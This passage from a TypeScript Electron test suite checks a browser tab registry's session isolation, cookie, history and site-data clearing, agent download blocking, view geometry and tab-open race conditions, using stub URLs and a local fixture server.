        const persistentId = registry.snapshot().activeTabId!
        const persistentContents = registry.target(persistentId)
        const persistentSession = persistentContents.session
        await persistentSession.cookies.set({
          url: 'https://example.org/',
          name: 'persistent-site',
          value: 'clear',
        })
        await registry.clearData({ kind: 'clear-site-data', origin: 'https://example.org' })
        return {
          tabs: registry.snapshot().tabs.map((tab) => tab.tabId),
          firstId,
          secondId,
          firstSessionSame: registry.target(firstId!).session === firstSession,
          secondSessionSame: registry.target(secondId!).session === secondSession,
          firstCookies: await firstSession.cookies.get({ url: 'https://example.org/' }),
          secondCookies: await secondSession.cookies.get({ url: 'https://example.net/' }),
          persistentCookies: await persistentSession.cookies.get({ url: 'https://example.org/' }),
          persistentDestroyed: persistentContents.isDestroyed(),
        }
      })
      assert.deepEqual(result.tabs, [result.firstId, result.secondId])
      assert.equal(result.firstSessionSame, true)
      assert.equal(result.secondSessionSame, true)
      assert.equal(
        result.firstCookies.some((cookie) => cookie.name === 'first-agent'),
        true
      )
      assert.equal(
        result.secondCookies.some((cookie) => cookie.name === 'second-agent'),
        true
      )
      assert.equal(
        result.persistentCookies.some((cookie) => cookie.name === 'persistent-site'),
        false
      )
      assert.equal(result.persistentDestroyed, true)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent download blocking is process-local and resets with a new browser Session',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-session-reset-'))
    const first = await launchRegistryProbe('', temporary)
    try {
      const blocked = await first.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        await registry.agentNavigate(tabId, 'https://example.org/page', 'https://example.org')
        prototype.loadURL = originalLoad
        const isolatedContents = registry.target(tabId)
        let prevented = false
        const event = {
          preventDefault: () => {
            prevented = true
          },
        } as Electron.Event
        const item = {
          getURLChain: () => ['https://example.org/file'],
          getURL: () => 'https://example.org/file',
          getFilename: () => 'file.txt',
          setSaveDialogOptions() {},
        } as unknown as Electron.DownloadItem
        isolatedContents.session.emit('will-download', event, item, isolatedContents)
        return prevented
      })
      assert.equal(blocked, true)
    } finally {
      await first.close()
    }
    const second = await launchRegistryProbe('', temporary)
    try {
      const restored = await second.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        Object.defineProperty(contents, 'loadURL', {
          value: async (url: string) => {
            Object.defineProperty(contents, 'getURL', { value: () => url, configurable: true })
            contents.emit('did-navigate', {} as Electron.Event, url, 200)
            contents.emit('dom-ready')
          },
        })
        await registry.dispatch({ kind: 'navigate', tabId, input: 'https://example.org/page' })
        let prevented = false
        let saveDialog = false
        const event = {
          preventDefault: () => {
            prevented = true
          },
        } as Electron.Event
        const item = (globalThis as unknown as BrowserFixture).downloadItem(
          'https://example.org/file',
          () => {
            saveDialog = true
          }
        )
        contents.session.emit('will-download', event, item, contents)
        return { prevented, saveDialog }
      })
      assert.deepEqual(restored, { prevented: false, saveDialog: true })
    } finally {
      await second.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'renderer navigation revokes native presentation until fresh bounds and close destroys it',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-renderer-lifecycle-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry, browserWindow } = globalThis as unknown as BrowserFixture
        await browserWindow.loadURL('about:blank')
        browserWindow.show()
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const bounds = {
          kind: 'bounds' as const,
          tabId,
          visible: true,
          x: 10,
          y: 20,
          width: 200,
          height: 100,
        }
        await registry.dispatch(bounds)
        const view = browserWindow.contentView.children[0] as WebContentsView
        await browserWindow.loadURL('about:blank#same-document')
        const sameDocumentVisible = view.getVisible()
        await browserWindow.loadURL('data:text/html,<title>Replacement renderer</title>')
        const revoked = !view.getVisible()
        const tabsRetained = registry.snapshot().tabs.length
        browserWindow.setSize(900, 600)
        const resizeHidden = !view.getVisible()
        await registry.dispatch(bounds)
        const rebound = view.getVisible()
        const crashed = new Promise<void>((resolve) =>
          browserWindow.webContents.once('render-process-gone', () => resolve())
        )
        browserWindow.webContents.forcefullyCrashRenderer()
        await crashed
        const crashHidden = !view.getVisible()
        await browserWindow.loadURL('about:blank')
        await registry.dispatch(bounds)
        await registry.dispatch({ kind: 'close', tabId })
        return {
          sameDocumentVisible,
          revoked,
          tabsRetained,
          resizeHidden,
          rebound,
          crashHidden,
          detached: !browserWindow.contentView.children.includes(view),
          tabsClosed: registry.snapshot().tabs.length,
        }
      })
      assert.equal(result.sameDocumentVisible, true)
      assert.equal(result.revoked, true)
      assert.equal(result.resizeHidden, true)
      assert.equal(result.tabsRetained, 1)
      assert.equal(result.rebound, true)
      assert.equal(result.crashHidden, true)
      assert.equal(result.detached, true)
      assert.equal(result.tabsClosed, 0)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'native browser bounds follow renderer zoom and window minimization without destroying tabs',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-geometry-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry, browserWindow } = globalThis as unknown as BrowserFixture
        await browserWindow.loadURL('about:blank')
        browserWindow.show()
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        browserWindow.webContents.setZoomFactor(1.25)
        await registry.dispatch({
          kind: 'bounds',
          tabId,
          visible: true,
          x: 20,
          y: 40,
          width: 100,
          height: 80,
        })
        const view = browserWindow.contentView.children[0] as WebContentsView
        const zoomed = view.getBounds()
        const minimized = new Promise<void>((resolve) =>
          browserWindow.once('minimize', () => resolve())
        )
        browserWindow.minimize()
        await minimized
        const hidden = !view.getVisible()
        const restored = new Promise<void>((resolve) => browserWindow.once('restore', resolve))
        browserWindow.restore()
        await restored
        await registry.dispatch({
          kind: 'bounds',
          tabId,
          visible: false,
          x: 20,
          y: 40,
          width: 100,
          height: 80,
        })
        return {
          zoomed,
          hidden,
          tabs: registry.snapshot().tabs.length,
          inactive: !view.getVisible(),
        }
      })
      assert.deepEqual(result.zoomed, { x: 25, y: 50, width: 125, height: 100 })
      assert.equal(result.hidden, true)
      assert.equal(result.inactive, true)
      assert.equal(result.tabs, 1)
    } finally {
      await fixture.close()
    }
  }
)

test(
  'browser history follows product home while its persistent Session is isolated from the default Session',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-profile-home-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const storage = await application.evaluate(async ({ session }) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        return {
          browser: registry.target(registry.snapshot().activeTabId!).session.storagePath,
          default: session.defaultSession.storagePath,
        }
      })
      assert.ok(storage.browser?.startsWith(join(temporary, 'sessionData', 'Partitions')))
      assert.notEqual(storage.browser, storage.default)
      assert.equal(existsSync(join(temporary, 'home', 'browser', 'history.sqlite3')), true)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'fresh browser partition persists cookies across restart without leaking between product homes',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-profile-fresh-'))
    const browserHome = join(temporary, 'home', 'browser')
    let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
    try {
      assert.equal(existsSync(browserHome), false)
      application = await launchRegistryProbe('', temporary)
      const first = await application.evaluate(async ({ session }) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const browserSession = registry.target(registry.snapshot().activeTabId!).session
        await browserSession.cookies.set({
          url: 'https://example.org/',
          name: 'profile-probe',
          value: 'persisted',
          expirationDate: Date.now() / 1_000 + 3_600,
        })
        await session.defaultSession.cookies.set({
          url: 'https://example.org/',
          name: 'default-probe',
          value: 'persisted',
          expirationDate: Date.now() / 1_000 + 3_600,
        })
        await browserSession.cookies.flushStore()
        await session.defaultSession.cookies.flushStore()
        browserSession.flushStorageData()
        return {
          storagePath: browserSession.storagePath,
          cookies: await browserSession.cookies.get({ url: 'https://example.org/' }),
          defaultCookies: await session.defaultSession.cookies.get({ url: 'https://example.org/' }),
        }
      })
      assert.equal(existsSync(browserHome), true)
      assert.ok(first.storagePath?.startsWith(join(temporary, 'sessionData', 'Partitions')))
      assert.equal(
        first.cookies.find((cookie) => cookie.name === 'profile-probe')?.value,
        'persisted'
      )
      assert.equal(
        first.cookies.some((cookie) => cookie.name === 'default-probe'),
        false
      )
      assert.equal(
        first.defaultCookies.some((cookie) => cookie.name === 'profile-probe'),
        false
      )
      const exited = once(application.process(), 'exit')
      await application.evaluate(async ({ app }) => {
        setTimeout(() => app.quit(), 100)
      })
      await exited
      application = await launchRegistryProbe('', temporary)
      const second = await application.evaluate(async ({ session }) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        return {
          path: registry.target(registry.snapshot().activeTabId!).session.storagePath,
          browser: await registry
            .target(registry.snapshot().activeTabId!)
            .session.cookies.get({ url: 'https://example.org/' }),
          default: await session.defaultSession.cookies.get({ url: 'https://example.org/' }),
        }
      })
      assert.equal(second.path, first.storagePath)
      assert.equal(
        second.browser.find((cookie) => cookie.name === 'profile-probe')?.value,
        'persisted',
        JSON.stringify(second.browser)
      )
      assert.equal(
        second.default.find((cookie) => cookie.name === 'default-probe')?.value,
        'persisted'
      )
      await application.close()
      application = await launchRegistryProbe('', temporary, false, join(temporary, 'other-home'))
      const other = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const browserSession = registry.target(registry.snapshot().activeTabId!).session
        return {
          path: browserSession.storagePath,
          cookies: await browserSession.cookies.get({ url: 'https://example.org/' }),
        }
      })
      assert.notEqual(other.path, first.storagePath)
      assert.equal(
        other.cookies.some((cookie) => cookie.name === 'profile-probe'),
        false
      )
    } finally {
      await application?.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'selected browser data types clear cookies independently of history and cache',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-selected-clear-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const history = createBrowserHistory(join(temporary, 'home', 'browser'))
      history.record('https://example.org/visited', 'Retained visit')
      history.close()
      const result = await application.evaluate(async (electron) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const browserSession = registry.target(registry.snapshot().activeTabId!).session
        await browserSession.cookies.set({
          url: 'https://example.org/',
          name: 'selected-probe',
          value: 'one',
        })
        const before = registry.queryHistory({ offset: 0, limit: 10 }).total
        const cacheDeleted = await registry.clearData({ kind: 'clear-selected', types: ['cache'] })
        const afterCache = await browserSession.cookies.get({ url: 'https://example.org/' })
        const cookieDeleted = await registry.clearData({
          kind: 'clear-selected',
          types: ['cookies'],
        })
        const afterCookies = await browserSession.cookies.get({ url: 'https://example.org/' })
        const after = registry.queryHistory({ offset: 0, limit: 10 }).total
        await browserSession.cookies.set({
          url: 'https://example.org/',
          name: 'selected-probe',
          value: 'two',
        })
        const combinedDeleted = await registry.clearData({
          kind: 'clear-selected',
          types: ['history', 'cookies'],
        })
        const afterCombined = await browserSession.cookies.get({ url: 'https://example.org/' })
        const historyAfterCombined = registry.queryHistory({ offset: 0, limit: 10 }).total
        const mainCookies = await electron.session.defaultSession.cookies.get({
          url: 'https://example.org/',
        })
        return {
          before,
          cacheDeleted,
          cookieDeleted,
          afterCache,
          afterCookies,
          after,
          combinedDeleted,
          afterCombined,
          historyAfterCombined,
          mainCookies,
        }
      })
      assert.equal(result.before, 1)
      assert.equal(result.cacheDeleted, 0)
      assert.equal(
        result.afterCache.some((cookie) => cookie.name === 'selected-probe'),
        true
      )
      assert.equal(result.cookieDeleted, 0)
      assert.equal(
        result.afterCookies.some((cookie) => cookie.name === 'selected-probe'),
        false
      )
      assert.equal(result.after, 1)
      assert.equal(result.combinedDeleted, 1)
      assert.equal(
        result.afterCombined.some((cookie) => cookie.name === 'selected-probe'),
        false
      )
      assert.equal(result.historyAfterCombined, 0)
      assert.equal(result.mainCookies.length, 0)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'selected data applies the cutoff only to history while clearing all cookies',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-range-clear-'))
    const history = createBrowserHistory(join(temporary, 'home', 'browser'))
    history.record('https://example.org/old', 'Older visit', 1000)
    history.record('https://example.org/recent', 'Recent visit', 2000)
    history.close()
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const browserSession = registry.target(registry.snapshot().activeTabId!).session
        await browserSession.cookies.set({
          url: 'https://example.org/',
          name: 'range-probe',
          value: 'one',
        })
        const deleted = await registry.clearData({
          kind: 'clear-selected',
          types: ['history', 'cookies', 'storage', 'cache'],
          since: 1500,
        })
        return {
          deleted,
          visits: registry.queryHistory({ offset: 0, limit: 10 }).items,
          cookies: await browserSession.cookies.get({ url: 'https://example.org/' }),
          tabs: registry.snapshot().tabs.length,
        }
      })
      assert.equal(result.deleted, 1)
      assert.deepEqual(
        result.visits.map((visit) => visit.title),
        ['Older visit']
      )
      assert.equal(
        result.cookies.some((cookie) => cookie.name === 'range-probe'),
        false
      )
      assert.equal(result.tabs, 0)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'selected data clearing preserves isolated sessions and invalidates only cleared profile targets',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-selected-isolation-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open', input: `${url}/local` })
        const localId = registry.snapshot().activeTabId!
        const localContents = registry.target(localId)
        const localSession = localContents.session
        await localSession.cookies.set({ url, name: 'local-probe', value: 'retained' })
        await registry.dispatch({ kind: 'open' })
        const agentId = registry.snapshot().activeTabId!
        const agentContents = registry.target(agentId)
        const prototype = Object.getPrototypeOf(agentContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, target: string) {
          Object.defineProperty(this, 'getURL', { value: () => target, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, target, 200)
          this.emit('dom-ready')
        }
        try {
          await registry.agentNavigate(agentId, 'https://example.org/page', 'https://example.org')
        } finally {
          prototype.loadURL = originalLoad
        }
        const isolatedContents = registry.target(agentId)
        const isolatedSession = isolatedContents.session
        await isolatedSession.cookies.set({
          url: 'https://example.org/',
          name: 'agent-probe',
          value: 'retained',
        })
        const generationBefore = registry.agentTarget(agentId).generation
        await registry.dispatch({ kind: 'open' })
        const persistentId = registry.snapshot().activeTabId!
        const persistentContents = registry.target(persistentId)
        const persistentSession = persistentContents.session
        await persistentSession.cookies.set({
          url: 'https://example.net/',
          name: 'persistent-probe',
          value: 'clear',
        })
        const invalidated: string[] = []
        const unsubscribe = registry.onAgentTargetInvalidated((tabId) => invalidated.push(tabId))
        await registry.clearData({ kind: 'clear-selected', types: ['cookies'] })
        unsubscribe()
        return {
          remaining: registry.snapshot().tabs.map((tab) => tab.tabId),
          localId,
          agentId,
          localSessionSame: registry.target(localId).session === localSession,
          agentSessionSame: registry.target(agentId).session === isolatedSession,
          localCookies: await localSession.cookies.get({ url }),
          agentCookies: await isolatedSession.cookies.get({ url: 'https://example.org/' }),
          persistentCookies: await persistentSession.cookies.get({ url: 'https://example.net/' }),
          persistentDestroyed: persistentContents.isDestroyed(),
          generationAfter: registry.agentTarget(agentId).generation,
          generationBefore,
          invalidated,
          persistentId,
        }
      }, origin)
      assert.deepEqual(result.remaining, [result.localId, result.agentId])
      assert.equal(result.localSessionSame, true)
      assert.equal(result.agentSessionSame, true)
      assert.equal(
        result.localCookies.some((cookie) => cookie.name === 'local-probe'),
        true
      )
      assert.equal(
        result.agentCookies.some((cookie) => cookie.name === 'agent-probe'),
        true
      )
      assert.equal(
        result.persistentCookies.some((cookie) => cookie.name === 'persistent-probe'),
        false
      )
      assert.equal(result.persistentDestroyed, true)
      assert.equal(result.generationAfter, result.generationBefore)
      assert.ok(result.invalidated.length >= 1)
      assert.ok(result.invalidated.every((tabId) => tabId === result.persistentId))
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'history-only clearing does not cancel an in-flight Agent navigation',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-history-agent-navigation-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        let issued!: () => void
        let release!: () => void
        const started = new Promise<void>((resolve) => {
          issued = resolve
        })
        const held = new Promise<void>((resolve) => {
          release = resolve
        })
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          issued()
          await held
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        try {
          const navigation = registry
            .agentNavigate(tabId, 'https://example.org/page', 'https://example.org')
            .then(
              () => 'completed',
              (error) => String(error)
            )
          await started
          await registry.clearData({ kind: 'clear-history' })
          const stillPending = await Promise.race([
            navigation.then(() => false),
            new Promise<true>((resolve) => setTimeout(() => resolve(true), 50)),
          ])
          release()
          return { stillPending, outcome: await navigation }
        } finally {
          prototype.loadURL = originalLoad
          release?.()
        }
      })
      assert.deepEqual(result, { stillPending: true, outcome: 'completed' })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'selected profile clearing does not interrupt navigation in an unaffected Agent session',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-selected-agent-navigation-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        try {
          await registry.agentNavigate(tabId, 'https://example.org/page', 'https://example.org')
        } finally {
          prototype.loadURL = originalLoad
        }
        const agentContents = registry.target(tabId)
        const agentSession = agentContents.session
        let issued!: () => void
        let release!: () => void
        const started = new Promise<void>((resolve) => {
          issued = resolve
        })
        const held = new Promise<void>((resolve) => {
          release = resolve
        })
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          issued()
          await held
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        try {
          const navigation = registry
            .agentNavigate(tabId, 'https://example.org/next', 'https://example.org')
            .then(
              () => 'completed',
              (error) => String(error)
            )
          await started
          await registry.clearData({ kind: 'clear-selected', types: ['cookies'] })
          const stillPending = await Promise.race([
            navigation.then(() => false),
            new Promise<true>((resolve) => setTimeout(() => resolve(true), 50)),
          ])
          release()
          return {
            stillPending,
            outcome: await navigation,
            sessionSame: registry.target(tabId).session === agentSession,
          }
        } finally {
          prototype.loadURL = originalLoad
          release?.()
        }
      })
      assert.deepEqual(result, { stillPending: true, outcome: 'completed', sessionSame: true })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'local serve pages never enter browser history and clearing data closes browser views',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-history-local-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open', input: `${url}/local` })
        const before = registry.queryHistory({ offset: 0, limit: 10 })
        const deleted = await registry.clearData({ kind: 'clear-all' })
        return {
          before,
          deleted,
          tabs: registry.snapshot().tabs.length,
          after: registry.queryHistory({ offset: 0, limit: 10 }),
        }
      }, origin)
      assert.equal(result.before.total, 0)
      assert.equal(result.deleted, 0)
      assert.equal(result.tabs, 0)
      assert.equal(result.after.total, 0)
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'navigating a newly opened tab does not let its interrupted blank load close the tab',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => response.end('<title>New page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-open-navigation-race-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry, browserWindow } = globalThis as unknown as BrowserFixture
        const prototype = Object.getPrototypeOf(browserWindow.webContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        let started!: () => void
        let rejectBlank!: (error: Error) => void
        const blankStarted = new Promise<void>((resolve) => {
          started = resolve
        })
        const blankLoad = new Promise<void>((_resolve, reject) => {
          rejectBlank = reject
        })
        prototype.loadURL = function (input) {
          if (input === 'about:blank') {
            started()
            return blankLoad
          }
          return originalLoad.call(this, input)
        }
        try {
          const opening = registry.dispatch({ kind: 'open' }).then(
            () => 'opened',
            (error) => String(error)
          )
          await blankStarted
          const tabId = registry.snapshot().activeTabId!
          const navigation = registry
            .dispatch({ kind: 'navigate', tabId, input: `${url}/page` })
            .then(
              () => 'navigated',
              (error) => String(error)
            )
          rejectBlank(new Error('ERR_ABORTED'))
          return {
            opening: await opening,
            navigation: await navigation,
            snapshot: registry.snapshot(),
            tabId,
          }
        } finally {
          prototype.loadURL = originalLoad
        }
      }, origin)
      assert.equal(result.opening, 'opened')
      assert.equal(result.navigation, 'navigated')
      assert.equal(result.snapshot.activeTabId, result.tabId)
      assert.equal(result.snapshot.tabs.length, 1)
      assert.equal(result.snapshot.tabs[0].url, `${origin}/page`)
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'a failed initial blank load still removes its unopened tab',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-blank-load-failure-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry, browserWindow } = globalThis as unknown as BrowserFixture
        const prototype = Object.getPrototypeOf(browserWindow.webContents) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = function (input) {
          return input === 'about:blank'
            ? Promise.reject(new Error('blank load failed'))
            : originalLoad.call(this, input)
        }
        try {
          const opening = await registry.dispatch({ kind: 'open' }).then(
            () => 'opened',
            (error) => String(error)
          )
          return { opening, snapshot: registry.snapshot() }
        } finally {
          prototype.loadURL = originalLoad
        }
      })
      assert.match(result.opening, /blank load failed/)
      assert.equal(result.snapshot.tabs.length, 0)
      assert.equal(result.snapshot.activeTabId, null)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'a concurrent clear cannot let an in-flight tab open after the data sweep',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-clear-open-race-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const opening = registry.dispatch({ kind: 'open' }).then(
          () => 'opened',
          (error) => String(error)
        )
        const clearing = registry.clearData({ kind: 'clear-all' })
        return {
          opening: await opening,
          deleted: await clearing,
          tabs: registry.snapshot().tabs.length,
        }
      })
      assert.match(result.opening, /cdp_busy/)
      assert.equal(result.deleted, 0)
      assert.equal(result.tabs, 0)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'selected profile clearing rejects an in-flight persistent tab open',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-selected-open-race-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const opening = registry.dispatch({ kind: 'open' }).then(
          () => 'opened',
          (error) => String(error)
        )
        const clearing = registry.clearData({ kind: 'clear-selected', types: ['cookies'] })
        return {
          opening: await opening,
          deleted: await clearing,
          tabs: registry.snapshot().tabs.length,
        }
      })
      assert.match(result.opening, /cdp_busy/)
      assert.equal(result.deleted, 0)
      assert.equal(result.tabs, 0)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'site-data clear closes every tab sharing the persistent browser Session, not just a matching top-level URL',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-site-clear-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
      })
      const history = createBrowserHistory(join(temporary, 'home', 'browser'))
      history.record('https://example.org/visited', 'Cleared visit')
      history.record('https://iana.org/retained', 'Retained visit')
      history.close()
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open', input: `${url}/local` })
        const localId = registry.snapshot().activeTabId!
        await registry.dispatch({ kind: 'open' })
        const firstRemoteId = registry.snapshot().activeTabId!
        await registry.dispatch({ kind: 'open' })
        const secondRemoteId = registry.snapshot().activeTabId!
        const firstRemote = registry.target(firstRemoteId)
        const secondRemote = registry.target(secondRemoteId)
        const browserSession = firstRemote.session
        await browserSession.cookies.set({
          url: 'https://iana.org/',
          name: 'retained-site',
          value: 'yes',
        })
        await firstRemote.executeJavaScript("history.pushState({ visited: true }, '', '#visited')")
        const firstHadBackstack = firstRemote.navigationHistory.canGoBack()
        let missingOriginRejected = false
        try {
          await registry.clearData({ kind: 'clear-site-data' } as never)
        } catch {
          missingOriginRejected = true
        }
        const stateAfterInvalidClear = {
          tabs: registry.snapshot().tabs.length,
          history: registry.queryHistory({ offset: 0, limit: 10 }).total,
          cookie: (await browserSession.cookies.get({ url: 'https://iana.org/' })).some(
            (cookie) => cookie.name === 'retained-site'
          ),
        }
        const deleted = await registry.clearData({
          kind: 'clear-site-data',
          origin: 'https://example.org',
        })
        return {
          tabs: registry.snapshot().tabs.map((tab) => tab.tabId),
          localId,
          missingOriginRejected,
          stateAfterInvalidClear,
          deleted,
